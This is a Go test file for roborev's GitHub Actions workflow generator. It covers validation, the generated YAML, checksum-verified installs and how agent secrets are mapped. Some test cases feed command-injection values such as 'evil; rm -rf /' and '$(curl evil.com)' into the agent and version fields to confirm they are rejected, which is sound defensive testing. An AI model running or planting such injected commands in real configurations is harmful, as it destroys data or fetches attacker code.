package ghaction

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"gopkg.in/yaml.v3"

	"go.kenn.io/roborev/internal/testutil"
)

func TestValidate(t *testing.T) {
	tests := []struct {
		name    string
		cfg     WorkflowConfig
		wantErr string
	}{
		{
			name: "valid default",
			cfg:  DefaultConfig(),
		},
		{
			name: "valid multi-agent",
			cfg: WorkflowConfig{
				Agents: []string{"codex", "claude-code"},
			},
		},
		{
			name:    "kiro is not allowed in CI",
			cfg:     WorkflowConfig{Agents: []string{"kiro"}},
			wantErr: "requires GitHub credentials",
		},
		{
			name: "valid kilo agent",
			cfg:  WorkflowConfig{Agents: []string{"kilo"}},
		},
		{
			name:    "pi is not allowed in CI",
			cfg:     WorkflowConfig{Agents: []string{"pi"}},
			wantErr: "invalid agent",
		},
		{
			name:    "omp is not allowed in CI",
			cfg:     WorkflowConfig{Agents: []string{"omp"}},
			wantErr: "invalid agent",
		},
		{
			name:    "invalid agent",
			cfg:     WorkflowConfig{Agents: []string{"evil; rm -rf /"}},
			wantErr: "invalid agent",
		},
		{
			name:    "empty agents",
			cfg:     WorkflowConfig{Agents: []string{}},
			wantErr: "at least one agent",
		},
		{
			name: "invalid version",
			cfg: WorkflowConfig{
				Agents:         []string{"codex"},
				RoborevVersion: "$(curl evil.com)",
			},
			wantErr: "invalid roborev version",
		},
		{
			name: "valid version",
			cfg: WorkflowConfig{
				Agents:         []string{"codex"},
				RoborevVersion: "0.33.1",
			},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := tt.cfg.Validate()
			if tt.wantErr != "" {
				require.Error(t, err, "expected error")
				require.ErrorContains(t, err, tt.wantErr, "unexpected error")

			} else {
				require.NoError(t, err)
			}
		})
	}
}

func TestGenerate(t *testing.T) {
	tests := []struct {
		name        string
		cfg         WorkflowConfig
		wantStrs    []string
		notWantStrs []string
		envChecks   func(t *testing.T, env map[string]string)
	}{
		{
			name: "default config",
			cfg:  DefaultConfig(),
			wantStrs: []string{
				"name: roborev",
				"pull_request:",
				"Install roborev",
				"Install agents",
				"Run review",
				"roborev ci review",
				"--comment",
				"--gh-repo",
				"--pr",
				"OPENAI_API_KEY",
				"actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd",
				"set -euo pipefail",
				"@openai/codex@latest",
				"Pin agent CLI versions",
				`"$HOME/.local/bin"`,
				"$GITHUB_PATH",
				`"$HOME/.local/bin/roborev" version`,
				// Pin agent identity so Grok/Cursor collision and ambiguous
				// fallback cannot silently rewrite the matrix.
				`--agent "codex"`,
				`--synthesis-agent "codex"`,
			},
			notWantStrs: []string{
				"--commit",
				"--format json",
				"comment --pr",
				"actions/checkout@v4",
				"--local",
				"Post results",
				"/usr/local/bin",
				"--ignore-missing",
			},
			envChecks: func(t *testing.T, env map[string]string) {
				assert.Contains(t, env, "OPENAI_API_KEY", "expected OPENAI_API_KEY env var")
			},
		},
		{
			name: "multi agent",
			cfg: WorkflowConfig{
				Agents: []string{"codex", "claude-code"},
			},
			wantStrs: []string{
				"@openai/codex@latest",
				"@anthropic-ai/claude-code@latest",
				"OPENAI_API_KEY",
				"ANTHROPIC_API_KEY",
				`--agent "codex,claude-code"`,
				`--synthesis-agent "codex"`,
			},
		},
		{
			name: "grok agent pins agent and synthesis",
			cfg: WorkflowConfig{
				Agents: []string{"grok"},
			},
			wantStrs: []string{
				"XAI_API_KEY",
				"https://x.ai/cli/install.sh",
				`--agent "grok"`,
				`--synthesis-agent "grok"`,
			},
		},
		{
			name: "claude agent",
			cfg: WorkflowConfig{
				Agents: []string{"claude-code"},
			},
			wantStrs: []string{
				"ANTHROPIC_API_KEY",
				"@anthropic-ai/claude-code@latest",
			},
		},
		{
			name: "gemini agent",
			cfg: WorkflowConfig{
				Agents: []string{"gemini"},
			},
			wantStrs: []string{
				"GOOGLE_API_KEY",
				"@google/gemini-cli@latest",
			},
		},
		{
			name: "copilot agent",
			cfg: WorkflowConfig{
				Agents: []string{"copilot"},
			},
			wantStrs: []string{
				"@github/copilot@latest",
				"GH_TOKEN:",
			},
			envChecks: func(t *testing.T, env map[string]string) {
				assert.Equal(t, "${{ secrets.COPILOT_GITHUB_TOKEN }}", env["COPILOT_GITHUB_TOKEN"])
			},
		},
		{
			name: "pinned version",
			cfg: WorkflowConfig{
				Agents:         []string{"codex"},
				RoborevVersion: "0.33.1",
			},
			wantStrs: []string{
				`ROBOREV_VERSION="0.33.1"`,
			},
			notWantStrs: []string{
				"https://github.com/kenn-io/roborev/releases/latest",
			},
		},
		{
			name: "empty fields",
			cfg:  WorkflowConfig{},
			wantStrs: []string{
				"OPENAI_API_KEY",
				"@openai/codex@latest",
			},
		},
		{
			name: "opencode uses ANTHROPIC_API_KEY",
			cfg: WorkflowConfig{
				Agents: []string{"opencode"},
			},
			wantStrs: []string{
				"opencode-ai@latest",
				"ANTHROPIC_API_KEY",
				"different model provider",
			},
			envChecks: func(t *testing.T, env map[string]string) {
				assert.Contains(t, env, "ANTHROPIC_API_KEY", "expected ANTHROPIC_API_KEY in env")
			},
		},
		{
			name: "kilo gets multi-provider comment",
			cfg: WorkflowConfig{
				Agents: []string{"kilo"},
			},
			wantStrs: []string{
				"@kilocode/cli@latest",
				"ANTHROPIC_API_KEY",
				"different model provider",
				"default for kilo",
			},
			envChecks: func(t *testing.T, env map[string]string) {
				assert.Contains(t, env, "ANTHROPIC_API_KEY", "expected ANTHROPIC_API_KEY in env")
			},
		},
		{
			name: "dedupes env vars",
			cfg: WorkflowConfig{
				Agents: []string{"claude-code", "opencode"},
			},
			wantStrs: []string{
				"@anthropic-ai/claude-code@latest",
				"opencode-ai@latest",
			},
			envChecks: func(t *testing.T, env map[string]string) {
				assert.Contains(t, env, "ANTHROPIC_API_KEY", "expected ANTHROPIC_API_KEY in env")
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			out, err := Generate(tt.cfg)
			require.NoError(t, err, "Generate failed: %v", err)
			for _, want := range tt.wantStrs {
				assert.Contains(t, out, want)
			}
			for _, notWant := range tt.notWantStrs {
				assert.NotContains(t, out, notWant)
			}

			if tt.envChecks != nil || tt.name == "dedupes env vars" {
				var wf struct {
					Jobs map[string]struct {
						Steps []struct {
							Name string            `yaml:"name"`
							Env  map[string]string `yaml:"env"`
						} `yaml:"steps"`
					} `yaml:"jobs"`
				}
				if err := yaml.Unmarshal([]byte(out), &wf); err != nil {
					require.NoError(t, err, "failed to parse yaml: %v", err)
				}

				var reviewEnv map[string]string
				for _, job := range wf.Jobs {
					for _, step := range job.Steps {
						if step.Name == "Run review" {
							reviewEnv = step.Env
						}
					}
				}
				if tt.envChecks != nil {
					tt.envChecks(t, reviewEnv)
				}

				if tt.name == "dedupes env vars" {
					lines := strings.Split(out, "\n")
					envDefCount := 0
					for _, line := range lines {
						if strings.HasPrefix(strings.TrimSpace(line), "ANTHROPIC_API_KEY:") {
							envDefCount++
						}
					}
					assert.Equal(t, 1, envDefCount)
				}
			}
		})
	}
}

func TestGenerate_LatestVersionResolvesFromRedirect(t *testing.T) {
	bash, err := exec.LookPath("bash")
	if err != nil {
		t.Skip("bash not found")
	}
	out, err := Generate(DefaultConfig())
	require.NoError(t, err)
	start, end := strings.Index(out, "LATEST_URL="), strings.Index(out, "ARCHIVE=")
	require.Positive(t, start)
	require.Greater(t, end, start)
	lookup := out[start:end]
	for _, tt := range []struct{ name, url, want string }{
		{"tag", "https://github.com/kenn-io/roborev/releases/tag/v0.52.0", "0.52.0"},
		{"release page", "https://github.com/kenn-io/roborev/releases", ""},
		{"unprefixed tag", "https://github.com/kenn-io/roborev/releases/tag/0.52.0", ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			args := filepath.Join(t.TempDir(), "args")
			fake := `curl() {
local flags="" arg
for arg in "$@"; do
  case "$arg" in
    https://*) printf '%s\n' "$arg" >> "$CURL_ARGS" ;;
    -[!-]*) flags="$flags$arg" ;;
  esac
done
case "$flags" in *f*L*|*L*f*) ;; *) return 1 ;; esac
case " $* " in *" -w %{url_effective} "*) ;; *) return 1 ;; esac
case " $* " in *" -o /dev/null "*) ;; *) return 1 ;; esac
printf '%s' "$CURL_URL"
}
`
			cmd := exec.CommandContext(t.Context(), bash, "-euo", "pipefail", "-c", fake+lookup+"\nprintf '%s' \"$ROBOREV_VERSION\"")
			cmd.Env = append(os.Environ(), "CURL_ARGS="+args, "CURL_URL="+tt.url)
			got, err := cmd.CombinedOutput()
			if tt.want == "" {
				require.Error(t, err)
				assert.Contains(t, string(got), "could not resolve latest release tag")
			} else {
				require.NoError(t, err, "%s", got)
				assert.Equal(t, tt.want, string(got))
			}
			called, err := os.ReadFile(args)
			require.NoError(t, err)
			assert.Equal(t, "https://github.com/kenn-io/roborev/releases/latest\n", string(called))
		})
	}
}

func TestGenerate_InstallStepVerifiesExactArchiveChecksum(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("generated workflow runs on ubuntu-latest")
	}
	for _, tool := range []string{"bash", "awk", "sha256sum", "tar"} {
		if _, err := exec.LookPath(tool); err != nil {
			t.Skipf("%s not found", tool)
		}
	}

	const version = "0.80.0"
	const archiveName = "roborev_" + version + "_linux_amd64.tar.gz"

	out, err := Generate(WorkflowConfig{
		Agents:         []string{"codex"},
		RoborevVersion: version,
	})
	require.NoError(t, err)

	var workflow struct {
		Jobs map[string]struct {
			Steps []struct {
				Name string `yaml:"name"`
				Run  string `yaml:"run"`
			} `yaml:"steps"`
		} `yaml:"jobs"`
	}
	require.NoError(t, yaml.Unmarshal([]byte(out), &workflow))

	var installScript string
	for _, step := range workflow.Jobs["review"].Steps {
		if step.Name == "Install roborev" {
			installScript = step.Run
			break
		}
	}
	require.NotEmpty(t, installScript, "Install roborev step not found")

	archiveBytes := testutil.CreateTarGzip(t, []testutil.ArchiveEntry{
		{
			Name:    "roborev",
			Mode:    0o755,
			Content: "#!/bin/sh\necho \"roborev " + version + "\"\n",
		},
	})
	sum := sha256.Sum256(archiveBytes)
	archiveHash := hex.EncodeToString(sum[:])
	otherHash := strings.Repeat("a", 64)

	tests := []struct {
		name       string
		sha256sums string
		wantErr    string
	}{
		{
			name: "ignores provenance and sbom entries sharing archive prefix",
			sha256sums: strings.Join([]string{
				fmt.Sprintf("%s  %s", archiveHash, archiveName),
				fmt.Sprintf("%s  %s.intoto.jsonl", otherHash, archiveName),
				fmt.Sprintf("%s  %s.provenance.json", otherHash, archiveName),
				fmt.Sprintf("%s  %s.spdx.json", otherHash, archiveName),
			}, "\n") + "\n",
		},
		{
			name: "accepts binary asterisk, dot-slash prefix, and CRLF",
			sha256sums: strings.Join([]string{
				fmt.Sprintf("%s *./%s", archiveHash, archiveName),
				fmt.Sprintf("%s  %s.spdx.json", otherHash, archiveName),
			}, "\r\n") + "\r\n",
		},
		{
			name:       "fails when archive checksum mismatches",
			sha256sums: fmt.Sprintf("%s  %s\n", otherHash, archiveName),
			wantErr:    "FAILED",
		},
		{
			name: "fails when only sidecar files match archive prefix",
			sha256sums: strings.Join([]string{
				fmt.Sprintf("%s  %s.intoto.jsonl", archiveHash, archiveName),
				fmt.Sprintf("%s  %s.provenance.json", archiveHash, archiveName),
				fmt.Sprintf("%s  %s.spdx.json", archiveHash, archiveName),
			}, "\n") + "\n",
			wantErr: "expected 1 checksum entry for " + archiveName + ", found 0",
		},
		{
			name: "fails when SHA256SUMS has duplicate archive entries",
			sha256sums: strings.Join([]string{
				fmt.Sprintf("%s  %s", archiveHash, archiveName),
				fmt.Sprintf("%s  %s", archiveHash, archiveName),
			}, "\n") + "\n",
			wantErr: "expected 1 checksum entry for " + archiveName + ", found 2",
		},
	}

	fakeCurl := `curl() {
local url=""
for arg in "$@"; do
  case "$arg" in
    https://*) url="$arg" ;;
  esac
done
case "$url" in
  */SHA256SUMS) cp "$FIXTURE_DIR/SHA256SUMS" SHA256SUMS ;;
  */"$ARCHIVE") cp "$FIXTURE_DIR/$ARCHIVE" "$ARCHIVE" ;;
  *) echo "unexpected curl url: $url" >&2; return 1 ;;
esac
}
`

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			workDir := t.TempDir()
			fixtureDir := t.TempDir()
			homeDir := t.TempDir()
			ghPathFile := filepath.Join(t.TempDir(), "github_path")
			require.NoError(t, os.WriteFile(filepath.Join(fixtureDir, archiveName), archiveBytes, 0o600))
			require.NoError(t, os.WriteFile(filepath.Join(fixtureDir, "SHA256SUMS"), []byte(tt.sha256sums), 0o600))

			cmd := exec.CommandContext(t.Context(), "bash", "-c", fakeCurl+installScript)
			cmd.Dir = workDir
			cmd.Env = append(os.Environ(),
				"HOME="+homeDir,
				"GITHUB_PATH="+ghPathFile,
				"FIXTURE_DIR="+fixtureDir,
			)
			got, err := cmd.CombinedOutput()
			if tt.wantErr != "" {
				require.Error(t, err, "expected failure, output: %s", got)
				assert.Contains(t, string(got), tt.wantErr)
				_, statErr := os.Stat(filepath.Join(homeDir, ".local", "bin", "roborev"))
				assert.ErrorIs(t, statErr, os.ErrNotExist, "roborev should not be installed on checksum failure")
				return
			}

			require.NoError(t, err, "install step failed: %s", got)
			assert.Contains(t, string(got), archiveName+": OK")
			assert.Contains(t, string(got), "roborev "+version)
			ghPath, err := os.ReadFile(ghPathFile)
			require.NoError(t, err)
			assert.Equal(t, filepath.Join(homeDir, ".local", "bin")+"\n", string(ghPath))
			for _, leftover := range []string{archiveName, "SHA256SUMS", "verify.txt"} {
				_, statErr := os.Stat(filepath.Join(workDir, leftover))
				assert.ErrorIs(t, statErr, os.ErrNotExist, "%s should be cleaned up", leftover)
			}
		})
	}
}

func TestGenerate_DraftPolicy(t *testing.T) {
	defaultGuard := "${{ !github.event.pull_request.draft }}"
	for _, tt := range []struct {
		name          string
		includeDrafts bool
		wantGuard     *string
	}{
		{name: "default", wantGuard: &defaultGuard},
		{name: "include drafts", includeDrafts: true},
	} {
		t.Run(tt.name, func(t *testing.T) {
			cfg := DefaultConfig()
			cfg.IncludeDrafts = tt.includeDrafts
			out, err := Generate(cfg)
			require.NoError(t, err)
			var workflow struct {
				On struct {
					PullRequest struct {
						Types []string `yaml:"types"`
					} `yaml:"pull_request"`
				} `yaml:"on"`
				Concurrency map[string]any    `yaml:"concurrency"`
				Permissions map[string]string `yaml:"permissions"`
				Jobs        map[string]struct {
					If    *string `yaml:"if"`
					Steps []struct {
						Name string            `yaml:"name"`
						With map[string]any    `yaml:"with"`
						Env  map[string]string `yaml:"env"`
						Run  string            `yaml:"run"`
					} `yaml:"steps"`
				} `yaml:"jobs"`
			}
			require.NoError(t, yaml.Unmarshal([]byte(out), &workflow))
			assert := assert.New(t)
			assert.Equal([]string{"opened", "synchronize", "reopened", "ready_for_review"}, workflow.On.PullRequest.Types)
			assert.Equal(map[string]any{
				"group":              "roborev-${{ github.workflow }}-${{ github.event.pull_request.number }}",
				"cancel-in-progress": true,
			}, workflow.Concurrency)
			assert.Equal(map[string]string{"contents": "read", "pull-requests": "write"}, workflow.Permissions)
			review, ok := workflow.Jobs["review"]
			require.True(t, ok)
			assert.Equal(tt.wantGuard, review.If)
			require.Len(t, review.Steps, 4)
			assert.Equal(false, review.Steps[0].With["persist-credentials"])
			assert.Equal(0, review.Steps[0].With["fetch-depth"])
			assert.Equal("${{ secrets.GITHUB_TOKEN }}", review.Steps[3].Env["GH_TOKEN"])
			assert.Equal("${{ secrets.OPENAI_API_KEY }}", review.Steps[3].Env["OPENAI_API_KEY"])
			assert.Equal(`set -euo pipefail
roborev ci review \
  --agent "codex" \
  --synthesis-agent "codex" \
  --comment \
  --gh-repo "${{ github.repository }}" \
  --pr "${{ github.event.pull_request.number }}"
`, review.Steps[3].Run)
		})
	}
}

func TestAgentInstallCmd(t *testing.T) {
	tests := []struct {
		agent       string
		wantPkg     string
		notWantPkgs []string
	}{
		{
			agent:   "codex",
			wantPkg: "npm install -g @openai/codex@latest",
		},
		{
			agent:   "claude-code",
			wantPkg: "npm install -g @anthropic-ai/claude-code@latest",
		},
		{
			agent:   "gemini",
			wantPkg: "npm install -g @google/gemini-cli@latest",
			notWantPkgs: []string{
				"@anthropic-ai/gemini",
			},
		},
		{
			agent:   "copilot",
			wantPkg: "npm install -g @github/copilot@latest",
			notWantPkgs: []string{
				"gh extension install",
			},
		},
		{
			agent:   "cursor",
			wantPkg: "not available in CI",
		},
		{
			agent:   "kiro",
			wantPkg: "kiro.dev",
		},
		{
			agent:   "kilo",
			wantPkg: "@kilocode/cli@latest",
		},
		{
			agent:   "droid",
			wantPkg: "droid-cli",
		},
		{
			agent:   "pi",
			wantPkg: "@mariozechner/pi-coding-agent@latest",
		},
		{
			agent:   "grok",
			wantPkg: "https://x.ai/cli/install.sh",
		},
	}
	for _, tt := range tests {
		t.Run(tt.agent, func(t *testing.T) {
			cmd := AgentInstallCmd(tt.agent)
			assert.Contains(t, cmd, tt.wantPkg)
			for _, bad := range tt.notWantPkgs {
				assert.NotContains(t, cmd, bad)
			}
		})
	}
}

func TestGenerate_Injection_Rejected(t *testing.T) {
	tests := []struct {
		name string
		cfg  WorkflowConfig
	}{
		{
			name: "agent injection",
			cfg: WorkflowConfig{
				Agents: []string{"codex; rm -rf /"},
			},
		},
		{
			name: "version injection",
			cfg: WorkflowConfig{
				Agents:         []string{"codex"},
				RoborevVersion: "1.0.0$(curl evil)",
			},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := Generate(tt.cfg)
			require.Error(t, err, "expected Generate to reject config")
		})
	}
}

func TestWriteWorkflow_CreatesFile(t *testing.T) {
	dir := t.TempDir()
	outPath := filepath.Join(
		dir, ".github", "workflows", "roborev.yml")

	cfg := DefaultConfig()
	err := WriteWorkflow(cfg, outPath, false)
	require.NoError(t, err)

	content, err := os.ReadFile(outPath)
	require.NoError(t, err)
	assert.Contains(t, string(content), "name: roborev", "written file should contain workflow name")
}

func TestWriteWorkflow_ExistingFile_NoForce(t *testing.T) {
	dir := t.TempDir()
	outPath := filepath.Join(dir, "roborev.yml")

	if err := os.WriteFile(
		outPath, []byte("existing"), 0o644); err != nil {
		require.NoError(t, err)
	}

	cfg := DefaultConfig()
	err := WriteWorkflow(cfg, outPath, false)
	require.Error(t, err, "expected error for existing file without --force")
	assert.Contains(t, err.Error(), "already exists")

	content, err := os.ReadFile(outPath)
	require.NoError(t, err)
	assert.Equal(t, "existing", string(content), "existing file content should be preserved")
}

func TestWriteWorkflow_ExistingFile_Force(t *testing.T) {
	dir := t.TempDir()
	outPath := filepath.Join(dir, "roborev.yml")

	if err := os.WriteFile(
		outPath, []byte("existing"), 0o644); err != nil {
		require.NoError(t, err)
	}

	cfg := DefaultConfig()
	err := WriteWorkflow(cfg, outPath, true)
	require.NoError(t, err)

	content, err := os.ReadFile(outPath)
	require.NoError(t, err)
	assert.NotEqual(t, "existing", string(content), "force should have overwritten existing content")
	assert.Contains(t, string(content), "name: roborev", "overwritten file should contain workflow name")
}

func TestAgentEnvVar(t *testing.T) {
	tests := []struct {
		agent string
		want  string
	}{
		{"codex", "OPENAI_API_KEY"},
		{"claude-code", "ANTHROPIC_API_KEY"},
		{"gemini", "GOOGLE_API_KEY"},
		{"copilot", "COPILOT_GITHUB_TOKEN"},
		{"opencode", "ANTHROPIC_API_KEY"},
		{"kiro", "GITHUB_TOKEN"},
		{"kilo", "ANTHROPIC_API_KEY"},
		{"droid", "OPENAI_API_KEY"},
		{"pi", "OPENAI_API_KEY"},
		{"grok", "XAI_API_KEY"},
	}
	for _, tt := range tests {
		t.Run(tt.agent, func(t *testing.T) {
			got := AgentEnvVar(tt.agent)
			assert.Equal(t, tt.want, got)
		})
	}
}

func TestAgentSecrets(t *testing.T) {
	tests := []struct {
		name     string
		agents   []string
		wantLen  int
		wantVars []string
	}{
		{
			name:     "single agent",
			agents:   []string{"codex"},
			wantLen:  1,
			wantVars: []string{"OPENAI_API_KEY"},
		},
		{
			name:     "codex and opencode have separate keys",
			agents:   []string{"codex", "opencode"},
			wantLen:  2,
			wantVars: []string{"OPENAI_API_KEY", "ANTHROPIC_API_KEY"},
		},
		{
			name:     "dedupes by env var",
			agents:   []string{"claude-code", "opencode"},
			wantLen:  1,
			wantVars: []string{"ANTHROPIC_API_KEY"},
		},
		{
			name:     "multi env var",
			agents:   []string{"codex", "claude-code"},
			wantLen:  2,
			wantVars: []string{"OPENAI_API_KEY", "ANTHROPIC_API_KEY"},
		},
		{
			name:     "copilot has separate provider token",
			agents:   []string{"copilot"},
			wantLen:  1,
			wantVars: []string{"COPILOT_GITHUB_TOKEN"},
		},
		{
			name:     "copilot plus codex provider secrets",
			agents:   []string{"copilot", "codex"},
			wantLen:  2,
			wantVars: []string{"COPILOT_GITHUB_TOKEN", "OPENAI_API_KEY"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			secrets := AgentSecrets(tt.agents)
			assert.Len(t, secrets, tt.wantLen)
			for i, wantVar := range tt.wantVars {
				assert.Equal(t, wantVar, secrets[i].EnvVar)
			}
		})
	}
}
